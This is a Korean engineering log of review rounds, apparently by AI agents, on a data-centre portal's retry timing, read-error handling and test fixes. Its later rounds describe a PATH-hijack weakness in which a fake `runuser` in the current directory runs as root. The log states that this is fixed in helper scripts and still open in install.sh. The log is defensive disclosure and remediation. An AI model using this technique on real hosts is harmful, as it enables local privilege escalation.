      - N11c-2: 전수 표 시험을 넓혔다 — 세대 이름(…Rev · Revision · Gen · Generation 또는 그 낱말) · 읽기 갈래(`readError: true` · '읽기 실패' · ENOENT 갈래) · 근거 시험이 **그 모듈을 가져오는가**
        (변이 T2 — 같은 이름 settingsRev 를 다른 모듈 시험으로 통과) · IPAM 범위 정책 · 설정은 bump(이름만 틀렸다) · other-file 근거를 스캔 판정 시험으로 · `not-gen`(이름만 세대인 순수 함수 —
        `svcmon/trial.js latestGeneration`). 표 20행.
      - N11c-3: 정책 · 풀 열쇠의 설정 세대 조각 `s${settingsRev()}` 를 지키는 시험이 없었다(변이 K09 · K13 생존 — 회복은 u 비트가 보지만 평소 설정 저장 뒤 TTL 동안 옛 응답) → 저장 하나로 두 주소의
        열쇠가 바뀌는지 보는 시험(`revRecoverySweep11b`).
      - 시험 함정(메인): 시험 파일에서 **test() 사이에 최상위 await** 가 있으면 루트 `after()` 가 그 틈에 먼저 돌 수 있다 — 첫 판이 그래서 fs 흉내가 풀려 6 중 5 가 거짓 실패했다. 가져오기는 첫 test() 앞으로.
      - 변이(메인 · 사본) 21/21 잡힘(M08 은 첫 판 생존 — 라우트가 notMoved 를 먼저 봐 가렸다 → 저장소 호출 단언 추가 후 잡힘). 남긴 것: 전수 표는 여전히 정규식이다 —
        SQLite 세대(`svcstatus` · `cvp/l3` · `snaphist`)와 읽기 갈래가 다른 이름인 저장소는 표 밖이다(파일 열기 실패 부류는 별개 · 타협).
    - **화면 반증 11d회차(에이전트 — 11c 수정이 새 결함 둘을 만들어 부분 수정을 멈추고 구조로 고쳤다)**: must 0 · should 4 · nit 3 · 참고 3.
      - S11d-1(재현 · 11c 가 만든 회귀): 서비스 맵 · 물리서버 폴더의 재읽기 간격을 `nowMs() - at >= READ_RETRY_MS` 로 새로 썼다 — 벽시계가 뒤로 가면(NTP · RTC 첫 동기화) 그 차만큼
        다시 읽지 않고 쓰기를 거절했다(125회차 F2 와 같은 함정). 위 A 스윕은 손으로 고른 파일 12개만 봐 못 잡았다 → 간격 판정은 공용 `inRetryWindow` 하나 ·
        **소스 전체 훑기**(`leftover128` A0 — 세 모양: now 대 retryAt 한쪽 · retryAt 대 now · now - at 대 …RETRY…)로 고정했다. 훑기가 기존 한쪽 비교 6곳을 더 찾았다
        (랙 DB 색인 · 시리얼 기록 다시 채우기 · OS 저장소 DB 옮기기 · 서버 정보 · 부품 장애 단계 진행 기록 · 집중 모니터링 규칙) — 모두 공용 판정으로(간격이 늘어나는 곳은 그 길이를 따로 둔다).
        예외는 사유와 함께 표에(읽기 재시도가 아닌 수집 · 알림 주기 6곳 — 시계 역행 일반은 범위 밖).
      - S11d-2(재현): 스캔 데이터센터 판정의 11c 비트는 스캔 설정 하나만 덮었다 — DataCenter · 수집 서버 · vCenter 등록부도 읽기 오류에 던지지 않아(빈 값 · 마지막 원문) 못 읽은 판이
        같은 stat 으로 연장됐다 → 넷 모두 입력 오류(`inputs.errors`)로 싣고(수집 서버는 분류 문구만 — 위치 없음), **입력 오류가 있는 판은 토큰이 같아도 연장하지 않는다**(TTL 마다 다시 만든다).
      - S11d-3: OS 저장소 DB 모드에서 미룬 들여오기가 회복돼 행을 들여와도 세대가 그대로였다 → 들여오기 커밋 뒤 세대를 올린다(기동 · 옮기기 · 미룬 들여오기 공통) ·
        R3 JSON → DB 옮기기도 맵을 DB 행으로 다시 만드니 세대를 올린다(내보내기 전 DB 에만 들어간 행 — 시험 ㉝c · ㉝d).
      - S11d-4(재현 · 11c 가 만든 회귀): 두 파일 저장소에서 한 파일은 읽기 오류 · 다른 파일은 손상이면 표지가 `readError` 하나라 503 · 화면이 '손상이 아니고 원본은 그대로' 라고 말했다 →
        표지에 `mixed` · `readFiles` · `corruptFiles`, 사유는 `util/storeUnreadReason.js` 하나(두 라우트), 화면은 `storeUnreadNote` 섞임 갈래(읽기 오류를 먼저 고치게 하고 그 뒤 손상 조치).
        초기화는 읽기 오류가 하나라도 남은 동안 거절(보수 — 409 사유가 '그 뒤 손상 파일만 초기화할 수 있다' 를 말한다).
      - S11d-5: 엣지 push 가 세대를 try 밖에서 읽었다(적재가 던지면 진행 표지가 영영 남음) → try 안. S11d-6: 물리서버 폴더 쓰기 거절 · 찾기 503(`unreadable()`)이 읽기 오류에도 '초기화' 를 권했다 → GET 과 같은 판정 ·
        화면 문구 '새로고침하면 풀립니다' → '잠시 지나(서버가 다시 읽는 간격) 새로고침'.
      - R2(재현 · 데이터 유실 — 메인이 함께 고침): 사용자 릴리스 노트(`release-notes.js`)가 읽기 오류에도 원본을 `.corrupt.*` 로 옮겨 다음 관리자 저장이 한 건만 든 파일을 썼다 →
        공용 `readJsonFile`(손상만 보존) · 저장 · 삭제 409 `readError` · 목록 · 내장본은 읽기 오류 판을 캐시하지 않는다 · `existsSync` 제거. R1: 공통 기능 목록(`portalcheck/commonCatalog.js`)은 정상 판만 캐시.
      - 시험 `readErrRecover11c`(11d 절) · `leftover128` A0 · `realOsStamp3761` ㉝c ㉝d · `releaseNotesReadErr11d` · 웹 `storeUnreadNote11c`. 변이(메인 · 사본) 서버 33/33 · 웹 2/2.
      - ⚠ **정정(화면 반증 11e — 재현)**: 위 '소스 전체 훑기' 는 전수가 아니었다 — 세 모양 정규식 + 파일 단위 예외라 숫자 리터럴 간격(랙 가림 재료 기록 `Date.now() - _matLoadFailAt < 5000`) ·
        괄호가 든 식 · 예외 파일 안의 새 식을 통과시켰다. 'S11d-2 넷 모두 입력 오류로' 도 vcenters.json **손상**(형식 오류)은 빠졌고(읽기 오류만), 'S11d-5 → try 안' 은 유일한 호출부인 틱이
        try 밖에서 세대를 먼저 읽어 실제 경로에서는 닿지 않았다. 아래 11e회차에서 고쳤다.
    - **화면 반증 11e회차(에이전트 — 9dc6db0ac 반증)**: must 0 · should 3 · nit 4 · 참고 5. 반증하지 못한 것: 간격 변환 7곳의 창 · 섞임 표지와 두 라우트 · OS 세대 · 노트 409 · 공통 목록 캐시.
      - S1(재현): 랙 가림 재료 기록을 못 읽은 뒤 5초 간격이 한쪽 비교 — 시계가 뒤로 가면 그만큼 조회 계정 랙 요청이 503 → `MAT_RETRY_MS` + `inRetryWindow`(시험 `rackMaterial1127` ③b — 간격 안 · 역행 · 지남).
      - S2(재현): 스캔 데이터센터 판정 memo 시한 `now - at < TTL` 이 한쪽 비교라 역행 동안 S11d-2 회복 장치(오류 판을 시한마다 다시 만듦)가 꺼졌다 → `inRetryWindow`(시험 `readErrRecover11c` '반증 11e S2').
      - S3(재현): 엣지 OS push 틱이 try 밖에서 세대를 읽어 적재가 던지면 타이머 콜백이 던지고 상태(`last`)는 비었다(무음 실패) → 틱도 감싸고(못 읽으면 보내러 가서 실패를 상태에 남김) ·
        한 시간 전체 전송 간격도 `inRetryWindow`. 소스 글자 위치 시험을 걷어 내고 실제 진입 함수(틱 · `pushOsScanNow`)를 부르는 시험(`readErrRecover11e` S3 — 세대 주입은 `_setOsStoreGenForTest`,
        진입 함수 서명은 인자 없이 그대로: `edgeSweep2574` IMP-06).
      - N1(재현): vcenters.json 손상은 `loadVcenterConfig` 가 콘솔만 찍고 빈 목록(readError 없음)이라 입력 오류 없이 vCenter 0개 → 등록부 공용 판정(`vcenter/registry.js registryLoadError`)으로 손상 · 손상 보존본만 남음도 싣는다.
      - N2(합성 입력으로 확인): 훑기를 **식 단위로 다시 짰다**(`leftover128` A0) — 줄마다 비교 연산자의 앞뒤 피연산자를 괄호 짝을 맞춰 떼고, 한쪽에 지금 시각 · 어느 쪽이든 실패 · 재시도 이름
        (fail · err(낱말 조각) · retry · unread · backoff)이 있으면 걸린다. 예외는 **파일 + 식 글자**(파일 단위 금지)이고 낡은 예외도 실패. 탐침 자신을 11e 가 놓쳤다고 보인 모양으로 시험한다.
        한계: 한 줄 식만 · 이름이 이 꼴이 아닌 실패 시각은 못 본다(실패 시각 이름은 …FailAt · …RetryAt · …ErrAt 로). 같이 SSH 키 사용 기록 · OS DB 공간 대기의 손 양쪽 비교도 공용 판정으로.
      - N3(변이 생존 — 서버 정보 · 집중 모니터링 규칙의 간격 길이 0): 간격 안에는 디스크를 보지 않음 · 지남 · 역행을 실제로 부르는 시험(`readErrRecover11e`). 노트 라우트도 실제 호출로.
      - N4(재현 · 11d 이전부터): 노트 목록(`GET /release-notes`)이 읽기 오류 동안 사용자 노트가 빠진 판을 '기록 없음' 과 구별 없이 냈다 → `unread`(오류 코드만) · 화면 안내 줄(`releaseUnreadText`).
        참고: 노트 409 본문에 내부 칸 `status` 가 실렸다 → 라우트가 떼어 낸다.
      - 함께(메인 — 전량 시험에서): 11d 의 물리서버 폴더 GET 503 이 표지를 펼침(`...b`)으로만 실어 지속 503 판정 규칙(`rackR14fix1201` P14-1)이 못 봤다 → 표지를 글자로.
      - 범위 밖(타협): 읽기 재시도가 아닌 실패 · 물러남 시각의 한쪽 비교 37식(수집 · 통신 물러남 · 알림 간격 · 저장된 시한 · 표시 · 진단 — A0 예외 표)은 시계 역행 동안 그만큼 늦다.
        구조 해법(메모리 안 간격은 단조 시계)은 별건. 변이(메인 · 사본) 19/19.
      - ⚠ **정정(화면 반증 11f S1 — 변이로 재현)**: 위 N2 의 '예외는 파일 + 식 글자 · 낡은 예외도 실패' 와 11d 정정 줄의 '예외 파일 안의 새 식 … 11e회차에서 고쳤다' 는 일부만 맞았다 —
        예외를 `expr.includes(e)`(일부 글자)로 맞추고 개수를 세지 않아, 예외 글자를 접미사로 갖는 새 식(`(_readFail?.retryAt || 0) > now`)과 예외 파일 안의 같은 글자 새 식(`now < retryAt`)이 통과했다.
        아래 11f회차에서 고쳤다.
    - **화면 반증 11f회차(에이전트 — ca26efb0e 반증)**: must 0 · should 2 · nit 4 · 참고 5. 반증하지 못한 것: 11e 반영 7건(틱 try · 전체 전송 창 · vcenters 손상 · 랙 재료 간격 · 스캔 memo ·
      노트 unread · status 칸 — 수정 자리 변이 8/8 잡힘) · 두 변환의 동치 · 순환 import 없음 · 여러 줄 식 · 이름 꼴 밖 읽기 재시도 0건.
      - S1(변이로 재현): A0 예외를 **식 전체 글자 + 개수**로 맞춘다(같은 식이 하나 더 생겨도 걸리고 · 0 이면 낡은 예외). 피연산자 경계에 대입 · 같음(`=` `==` `!=`)과 마지막 `return` 을 더했다
        (N4: `if (isLongFailure(last)) return now - …` 가 앞 조건의 이름으로 걸렸다 — 그 예외는 지웠다. isidu 의 실제 실패 재시도 간격 `now - last.ts >= wait` 는 이름 꼴 밖 · 네트워크라 범위 밖).
      - S2(재현): 파일 값을 담는 핫패스 기억 캐시가 `now - _xAt < N` 한쪽 비교라 시계가 뒤로 가면 그 차만큼 굳었다 — 보안 설정(로그인 정책 · 단일 세션 · 세션 수명 · 데모 모드 · 사용자별 재정의)은
        기동 때 EACCES 의 엄격 값(OTP 전용 · 단일 세션 · 8시간)이 9시간 역행 뒤 1시간이 지나도 그대로였다(공용 읽기기의 30초 창은 이미 풀린 뒤). 같은 꼴: 비밀 보관 정책 · 흔적 · AD 정책 상태 ·
        서버 성능 측정 설정 · 사설 CA 번들 · Bareos 번들 신뢰 키 → 모두 `inRetryWindow`(역행하면 곧바로 다시 읽고 · 간격 안에는 예전처럼 디스크를 보지 않는다).
        함께: 랙 인벤토리 흡수 간격(역행 동안 새 태그가 가림 재료에 늦게 들었다 — 곧바로 모은다) · Bareos 요약 메일 '지금 보내 보기'(역행한 만큼 429 — 1분 창 안만).
        A0 가 기억 시각 이름(`_…At`)도 본다 — 남은 것은 예외 표에 사유(경고 · 정리 간격 · 통신 보류 · 기동 유예 · 재진입 상한 — svcstatus 는 역행 때 한쪽이 맞다: 양쪽이면 돌고 있는 회차를 겹쳐 띄운다 — ⚠ 11g N-c 정정: 반만 맞다 · 아래). ⚠ 11g SH1 정정: '파일 값 기억 캐시는 공용 판정만' 은 이 이름 꼴 안에서만 사실이었다(속성 꼴 `.at` 캐시 — 아래 11g회차).
      - N1: 로그인 실패 기록 예외의 사유 글자 정정(알림 간격이 아니라 증분 집계의 6시간 전체 재계산 주기). N2: 엣지 OS push 의 적재 실패(보낸 것 없음)를 '청크 0/1 보냄' 전송 실패로 말했다 →
        따로 말한다(오류 코드만 — 원문 경로 없음). N3(재현): 노트 목록 캐시 열쇠가 mtime · 크기뿐이라 적중 뒤 권한만 바뀐 읽기 오류에 unread 없이 옛 판(저장은 409) → 열쇠에 ctime
        (같은 stat 의 EIO 는 못 본다 — 목록 내용은 틀리지 않는다).
      - 참고 R4: 노트 못 읽음 안내의 서버 조치(파일 권한 · 디스크)를 비관리자에게도 보였다 → 비관리자에게는 '포탈 관리자에게 알려 주십시오'. R1 · R2(vcenters 손상 보존 · 두 번 읽기) · R3(폴더 503 글자)는
        그대로(기존 주기 경로와 같은 정책 · 입력이 바뀔 때만 · 동작 같음).
      - 범위 밖(타협 — 그대로): 월 이관 실패 시각(R5 — DB 값이라 역행이 재시작으로도 안 풀리고 `retryNow` 를 넘기는 라우트가 없다) · 통신 물러남 · 경고 · 정리 간격의 한쪽 비교(A0 예외 표).
        A0 는 한 줄 식 · 이름 규칙(…FailAt · …RetryAt · …ErrAt · _…At) 안만 본다. 구조 해법(메모리 안 간격은 단조 시계)은 별건.
      - 시험 `readErrRecover11f`(실제 진입 함수 — 보안 설정 재현 경과 · 사용자별 재정의 · AD · 서버 성능 · CA 번들 · push 문구 · 노트 ctime) · `leftover128` A0 · 웹 `releaseNoteText`.
        변이(메인 · 사본) 23/23(서버 21 · 웹 2).
    - **화면 반증 11g회차(에이전트 — 912c214c9 반증)**: must 0 · should 1 · nit 6 · 참고 9. 반증하지 못한 것: 11f 변환 8곳의 동치(역행 없을 때 옛 식과 같다 — 번들 신뢰 키 1ms 경계만 다르고 무해) ·
      ctime 열쇠(추가 syscall 없음) · 설정 문서 뒤집힌 28행 중 모듈 단위 한계 밖의 틀린 ✅ 없음 · 관련 시험 2439/2439.
      - ⚠ **정정(SH1 — 재현 3건)**: 11f 의 '파일 값을 담는 기억 캐시는 공용 inRetryWindow 만'(perf-db · A0 주석 · audits '11곳')은 **이름 꼴 `_xAt` 안에서만** 사실이었다. 시각을 객체 속성(`cur.at` ·
        `_cache.at` · `_vcModes.at`)에 두는 캐시는 A0 밖이라 같은 결함이 남았다 — 9시간 역행 뒤 1시간이 지나도 ① 엣지 사이트 위임 쓰기(게스트 디스크 등)가 전부 403(vcenters.json 읽기 오류 동안 담긴 빈 표)
        ② 집중 모니터링 · 아이실론 SSH 가 '키 없음' ③ 설정 상태 배지가 거짓 경고였다. 고침: 공용 캐시 도우미를 고쳐 그 꼴을 쓰는 곳을 한 번에 — `util/snapCache.js snapMemo`(모든 `memoJson` 라우트 캐시의 바탕) ·
        `util/sshKeyStore.js` → `inRetryWindow`. 재현 · 보안 자리도 같이: `routes/central.js` 수집 방식 표(requireSite) · `rma/agent.js` 자격 캐시(조회 · 정리 — 역행 동안 정리도 멈춰 102회차 '10분 폐기 지연' 이 D + 10분이 됐다) ·
        `security/secretScan.js` 결과 캐시.
      - N-c(정정): 11f 의 'svcstatus 재진입 가드는 역행 때 한쪽이 맞다' 는 반만 맞다 — 양쪽 비교면 돌고 있는 회차를 겹쳐 띄우지만, 그대로 두면 걸린 회차를 역행 폭 + 상한만큼 붙잡는다 →
        비교 바로 앞에서 기준 시각을 지금으로 당긴다(130회차 authGuard 꼴). N-d: `bareos/liveStatus.js` 는 '정리 · 저장 간격' 이 아니라 실시간 Director 조회 타이머의 유휴 정지(화면을 닫아도 역행 폭만큼 조회) → 같은 당김 · 예외 사유 정정.
        ⚠ 11h N1 정정: 이 당김은 '역행 뒤 바로잡힘' 에 멀쩡히 도는 회차의 가드를 놓았다(재현) — 두 곳 모두 단조 시계로 바꿨다(아래 11h회차).
      - N-b(재현): 엣지 OS push 적재 실패 문구를 코드만 싣자 원인이 사라졌다(SQLite 잠김 · 디스크 I/O 가 같은 `ERR_SQLITE_ERROR`) → 상태 문구는 코드만 그대로, 콘솔 줄에 `safeLoadText` 요약(따옴표 든 원문은 요약으로).
        N-e: 옮겨진 주석 제자리. N-f(재현): 설정 문서 생성기가 `makeJsonFileLoader` 만 쓰는 모듈을 빈칸으로 → 정규식에 더함(✅ 19행 — 모듈 단위 판정 한계는 그대로). N-a: 조사 '디스크을'(앞 커밋에서 고침).
      - 범위 밖(타협 — 그대로): 속성 꼴 한쪽 비교 411줄(11g 기준 · 11h 407줄) 전수 분류(대부분 수집 · 통신 간격 — 이름 규칙만으로 범위를 닫을 수 없다. 구조 해법은 메모리 안 간격을 **단조 시계** 공용 도우미로 — 다음 과제) ·
        무보고 알림 유예 `central/svcmonSilence.js` `now - startedAt < graceMs`(밑줄 없는 지역 이름 — 역행 D 동안 알림이 늦다 · 참고 5) · A0 의 `=` 경계가 '대입 오른쪽 비교' 를 놓침(실례 0) ·
        정적 고정만인 자리(비밀 보관 흔적 · 정책 · 번들 신뢰 · 랙 흡수 · 요약 메일 429 · 수집 방식 표 · RMA · 비밀 스캔 · 두 당김 — 동작 시험 없음).
      - 시험 `readErrRecover11f`(snapMemo 역행 재계산 · SSH 키 저장소 역행 재확인 · OS push 콘솔 원인 · 속성 꼴 소스 고정) · `leftover128` A0(당김 두 줄 예외 · 사유 정정). 변이(사본) 14/14(동작 4 · 소스 고정 8 · 생성기 대조 2).
    - **화면 반증 11h회차(에이전트 — 8d53ac65d 반증)**: must 0 · should 0 · nit 3(모두 재현) · 참고 10. 반증하지 못한 것: snapMemo 옛 · 새 판 17단계 동치(경계 · 진행 중 합류 · 세대 축출 ·
      dropSuperseded · LRU · ttl 0 · 음수 · NaN) · RMA 자격 캐시 경계(+10분−1ms 캐시 · +10분 조회 · 역행 즉시 조회 · 정상 10분 유지) · 문서 정정 문구 · 관련 시험 584/584.
      - N1(재현 · 옛 코드 대조): 11g 의 벽시계 당김이 '2시간 역행 → 바로잡힘(원래 + 10초)' 에 10초 돈 정상 회차의 가드를 놓아 새 회차가 겹쳐 떴다(옛 식은 지킴). 앞으로 튐(2시간)에는
        옛 식도 놓았다. → svcstatus 재진입 가드 · Bareos 실시간 조회 유휴 정지는 **프로세스 안 경과라 단조 시계(`performance.now()`)** — 뒤로 · 바로잡힘 · 앞으로 튐 모두 도는 회차를 지키고
        단조 경과가 상한을 넘을 때만 놓는다(동작 시험 · A0 예외 4줄 삭제). 130회차 authGuard 당김도 같은 성질(판독 — 탐침 넘김 시점만 · 그대로).
      - N2(재현): push 콘솔 원인이 코드 결함(TypeError — `(reading 'gen')` 따옴표)을 파일 읽기 요약 '보존본 파일을 직접 여세요' 로 말했다 → `util/atomicWrite.js safeRawLoadText`(안전한 원문만 ·
        아니면 '') + 오류 코드 · 이름(`— EACCES` · `— TypeError`). SQLite 잠김 · 디스크 I/O 는 원문 그대로 갈린다.
      - N3(재현 — 실제 라우트): `routes/api/vcInfo.js` 등록부 기억(`_reg.at` 30초)이 역행 + 1시간에도 읽기 오류의 빈 목록을 붙잡아 Linked Mode 노드가 등록 vCenter 와 짝을 못 지었다 → 공용 판정.
        참고 4(판독)의 같은 꼴도 공용 판정: 중앙 엣지 이름 기억(`_knownNames.at` — /fleet 검증) · 시리얼 색인 캐시와 `?refresh=1` 스로틀(역행 폭만큼 막혔다) · 월 저장소 집계 · 서비스 상태 계획 캐시.
        H1(변이 생존): snapMemo 경계를 1ms 옮겨도 시험이 통과했다 → 시한 1ms 전 적중 · 정확히 시한 재계산을 고정.
      - 범위 밖(타협 — 그대로): 수집 pull(`collector/puller.js`) · 서버 성능 폴러(`bmusage/poller.js`)의 주기 상한도 벽시계(같은 겹침 · 붙잡음 성질 — 시험이 벽시계 노화 훅 `_ageCycleForTest` 로 고정돼
        있다) · authGuard 당김 · 속성 꼴 407줄 · svcmonSilence 유예 — 모두 단조 시계 공용 도우미 과제(다음). 정적 고정만: 엣지 이름 기억 · 월 저장소 집계.
      - 시험 `readErrRecover11f` 11h(재진입 가드 뒤로 · 바로잡힘 · 앞으로 · 단조 상한 · 유휴 정지 가짜 타이머 · vcInfo 실제 라우트 · 계획 캐시 · 시리얼 색인 · TypeError 콘솔 · snapMemo 경계 · 소스) ·
        `leftover128` A0. 변이(사본) 16/16.
    - **화면 반증 11i회차(에이전트 — 83bbcfc66 반증)**: must 0 · should 0 · nit 2 · 참고 4. 반증하지 못한 것: 단조 시계 전환의 소비처(`_startedAt` 잔여 0 · `touchLive` 인자 호출 0 ·
      초기화 훅 영향 없음) · 뒤로 · 바로잡힘 · 앞으로(2시간 · +301초) 가드 유지와 단조 301초 해제 · 공용 판정 5곳의 경계 동치(0 · 1 · ttl−1 · ttl · ttl+1 · 10ttl · at=0 — 엣지 이름 기억만
      +5000ms 에서 1ms 일찍 · 무해) · `safeRawLoadText` 는 `safeLoadText` 출력의 부분 집합(17건 — 더 내보낸 것 0) · 관련 시험 1964/1964.
      - K1(재현): 새 N3 시험이 이름으로 거른 실행에서 거짓 실패 — 시험 등록 사이의 최상위 `await import` 동안 루트 `after` 가 읽기 오류 주입기를 먼저 풀었다 → import 를 첫 시험 위로
        (교훈 `common.md` '시험 · 반증 작업 교훈'). K2(변이 생존): 콘솔 꼬리의 코드 · 이름 순서를 시험이 못 잠갔다 → `/ — EACCES$/`. R2(변이 생존 — 이번 변경 전부터): 타이머가 돌 때
        `touchLive` 가 본 시각을 갱신하는지 → 다시 본 뒤 유휴 시한 안이면 멈추지 않음을 고정. 변이(사본) 3/3. 시험만 바뀌어 반증 회차를 더 돌리지 않았다(변이 · 거른 실행으로 확인).
      - 참고(그대로): 절전에서 깨면 Bareos 조회가 최대 120초 더 돈다(단조 시계는 절전 중 멈춘다 — 판독 · VMware 게스트의 단조 시계 동작은 확인 못 함) · 같은 최상위 await 구조의 시험 28파일(다음 점검 후보).
    - **CI 실패 → 반증 11j · 11k · 11l회차(권한 내리기 도구 찾기 — 2026-12-06)**: PR 의 CI 에서 `secResidual1127G2Sudo` G2c 가 rc=127(`env: 'runuser': No such file or directory`).
      원인: `vp_as_user` 가 이 셸의 PATH 로 확인(`type -P`)하고 `/usr/bin/env` 가 '내보낸' PATH 로 다시 찾았다 — 환경에 PATH 없이 시작한 bash 는 PATH 를 내보내지 않아 env 가 기본 경로에서 찾다 실패했다
      (경로가 다르면 확인하지 않은 다른 파일을 부를 수 있다). **정정**: 이 시험은 로컬에서 통과해 '반증 · 전량 시험 통과' 로 보고했지만, node 가 띄운 bash 가 표준 입력(소켓)을 보고
      `/etc/bash.bashrc` 를 읽어 nix 프로필이 PATH 를 export 한 덕이었다(교훈 `common.md`).
      - 회차: 11j(절대 경로 실행) → 반증 nit P1(재현 — 빈 · 해제 PATH 는 bash 가 현재 폴더에서 찾아 절대 경로로 돌려줌) · P2(재현 — `vp_safe_read` 도 같은 꼴) → 11k(빈 PATH 가드 · vp_safe_read) →
        반증 nit Q1(재현 — **POSIX 모드**(`POSIXLY_CORRECT` · sh 이름 · `--posix`)의 `type -P` 는 상대 결과를 현재 폴더 기준 절대 경로로 돌려줘 두 확인을 모두 지났다: PATH `/usr/bin:/bin:.` 이면
        현재 폴더의 가짜 runuser 가 root 로 실행 — 옛 판도 같았다). 같은 주장('상대로 찾은 도구는 쓰지 않는다')이 세 번째 꼴로 깨져 부분 수정을 멈추고 **구조를 바꿨다**(11l).
      - **구조(11l)**: 권한을 내리는 도구는 판정 하나 `vp_abs_tool <이름>` 로만 찾는다 — PATH 의 **절대 경로 항목만** 앞에서부터 훑어 처음 만나는 실행 가능한 일반 파일의 절대 경로(없으면 1).
        `type -P` · `command -v` · 해시 표 · 함수 · 별칭을 보지 않고, 이름에 `/` 는 거부, PATH 에 줄바꿈이 있으면 첫 줄 항목만(적게 찾는 쪽). 찾은 경로를 그대로 실행한다(다른 프로세스가 이름으로
        다시 찾지 않게). 쓰는 곳: `vp_as_user` 세 사본(release-verify-lib.sh · otp-enroll.sh · user-admin.sh — 도우미로 함께 복사 · 사본 일치 시험) · `vp_safe_read` · `_vp_verify_run`(설치본 도구로 하는 서명 확인) ·
        실행 래퍼(`declare -f` 목록). 못 찾았을 때의 사유 문구는 'PATH 의 절대 경로 항목에서 찾지 못함' 을 밝힌다(반증 11k R1).
      - 시험: G2c(`--norc` + 표준 입력 ignore 로 CI 조건 재현 · `exported=0 · 1` 를 셸 내장 명령으로 확인 · 상대 · 빈 · 해제 PATH · POSIX 세 모드 · 맨 이름 실행 소스 스윕) ·
        G2j(vp_safe_read 두 갈래 × 내보냄 두 경우 · POSIX 세 모드 · `_vp_verify_run` 소스 고정 — 이 함수는 행동 시험 없음) · G2k(vp_abs_tool — PATH 19가지 × 일반 · `--posix` · `POSIXLY_CORRECT` · sh 이름 — 모드마다 셸 안에서 POSIX 켜짐을 확인 · 현재 폴더에도 실행 파일을 둬 빈 · '.' 사례가 실제로 가른다 · 첫 일치).
      - 변이(사본): 11j 유효 10건 모두 잡힘(M2~M6 · 첫 실행 M8 · 기준 33ed335e7 고정 재실행 M1′ · M7′ · M7b · M8′) · 11k 5/5(기준 240c0a813) · 11l 9/9(기준 52db6b191 — 실행 래퍼에서 판정을 빼면
        런처 실행 시험 14건이 잡는다). **정정**: 첫 변이 실행은 '수정 전' 을 `HEAD` 로 잡아 도중 커밋 뒤 M7 · M8 이 수정본 함수로 돌았다 — M7 은 무의미하게 살아남아 제외, M1 은 기준이 흔들려 재실행으로 대체,
        첫 M8 은 실제로는 '수정 함수 + 시험 조건 되돌림' 이라 그 이름(+ 옛 함수)이 틀렸고 결과는 유효(반증 11k Q2 — 기록 시각으로 확인). 관련 시험 16파일 243건(통과 242 · 건너뜀 1).
      - 반증 기록: 11j must 0 · should 0 · nit 2 · 참고 5 / 11k must 0 · should 0 · nit 2 · 참고 4 / 11l(39613cfba) must 0 · should 1 · nit 2 · 참고 10 — 제품 코드 결함 0.
        11l S1(변이 생존 — 재현): '앞에서부터 첫 일치' 를 고정한 시험이 없었다(마지막 일치 변이가 관련 16파일을 통과) → G2k · G2c 에 두 절대 항목 사례. N1(재현): G2c 의 'sh 이름' 모드는
        spawn argv0 가 noTty 의 setsid 에 붙어 POSIX 가 꺼진 채 돌았다 → sh 라는 이름의 링크로 띄우고 모드마다 `[[ -o posix ]]` 를 확인. N2: G2k 의 현재 폴더 사례가 현재 폴더에 도구가 없어
        아무것도 가르지 못했다(작성 실수) → 현재 폴더에도 실행 파일. R5: 사유 문구에 '찾기 판정 실패' 도 포함. 변이(사본 · 기준 1bf5b210d) 3/3(마지막 일치 · type -P 꼴 판정 · 링크 없는 sh 모드).
        이후 바뀐 것은 시험 · 사유 문구뿐이라 반증 회차를 더 돌리지 않았다(변이로 확인 — 11i 와 같은 기준).
      - 참고(그대로): 남은 맨 이름 실행(`cat` 중계 · `true` pdeathsig 확인 · 호출부 명령의 첫 낱말 `env`)은 내린 뒤 · 권한 이득 없음이고 PATH 를 내보내지 않아도 기본 경로에서 찾힌다(실측) ·
        `setsid` · `timeout` · `stat` · `id` 같은 root 쪽 맨 이름 명령은 셸이 같은 조회로 확인 · 실행한다(PATH 에 상대 항목이 sbin 보다 앞서는 root 셸은 이 함수 밖에서도 현재 폴더를 실행한다 —
        권한 도구만 이 판정으로 좁혔다) · install.sh `vp_sec_can_run` 의 runuser 는 범위 밖(반증 11l R6 재현: PATH `/usr/bin:/bin:.` 이면 현재 폴더의 가짜가 root 로 실행 — 확인 · 실행이 같은 조회 ·
        `/usr/bin/test` 만 실행 · install.sh 는 useradd 같은 sbin 맨 이름을 여럿 부르므로 runuser 하나만 바꾸면 부분 수정 — 설치 스크립트 맨 앞 PATH 고정은 사용자 결정 대기) ·
        vp_abs_tool 이 정의되지 않은 경로(옛 형식 패키지 등)는 모두 실패 닫힘(vp_as_user 126 · vp_safe_read 12 · _vp_verify_run 3 — 반증 11l R5 실측) ·
        실행 권한 없는 runuser 만 있으면 setpriv 가 있어도 126 이던 것(type -P 는 실행 파일이 없으면 실행 못 하는 파일을 돌려준다 — 반증 11j R5)은 이제 setpriv 로 내린다(`-x` 판정 · G2k 는 판정만 시험 — vp_as_user 로는 판독) · Rocky 9 실제 호스트 · GitHub 러너의 bashrc 는 확인하지 않았다(결과로 추정).
    - **main 3.83.0 병합 반증 1(권한 내리기 · keys 런처 — 2026-12-06 에이전트)**: 세 경로(pty · 떼어 냄 · 터미널 없음)의 이름 떼기와 키 전달 · git 소스 래퍼(uid 65534 · 이상한 이름 0 ·
      VP_ROOT_ONLY 정리 · 표준 입력 중계 · 종료 코드) · 신호 전달 · 사본 일치(함수 9개 md5)를 실행으로 확인 — 결함 없음. 시험 공백과 참고를 고쳤다:
      - M4: pty 경로의 이름 떼기(envx)는 생성물 정규식만 지켰다 → G3c(python pty.fork)에 이상한 이름 · 함수 글자를 넣어 부르고 0 을 본다(`secResidual1127G2Sudo` — 변이 L6 잡힘).
      - M5: keys 런처의 SECRETS_KEY 한정 · 정리 순서 · `-p` 는 G2d 소스 정규식만 → 실제 런처가 도구에 넘기는 환경을 찍는 시험(`sshKeyImport3590` — 목록 · 키 가져오기 두 길:
        SECRETS_KEY 없음(portal.env 값 · root 셸 값 둘 다) · 이상한 이름 · 함수 글자 0 · bash -p · 키는 표준 입력으로). 변이 mb5 · mb6 · mb7 잡힘.
      - M6: `vp_env_scrub` 은 otp · users 를 위해 SECRETS_KEY 를 남기므로 root 셸이 export 한 값이 keys 도구까지 갔다 → keys(otp · users 밖) 런처는 `unset SECRETS_KEY`.
      - 범위 밖 지적: `vp_path_controllers` 가 `stat %F` 를 로캘 그대로 읽었다(번역된 stat 이면 'symbolic link' · 'directory' 비교가 어긋나 sticky 폴더 · 링크 길을 거절 — 닫는 쪽) → `LC_ALL=C`
        (시험: 번역하는 가짜 stat + 한글 로캘에서 sticky · 링크 길 판정 — 변이 L5 잡힘).
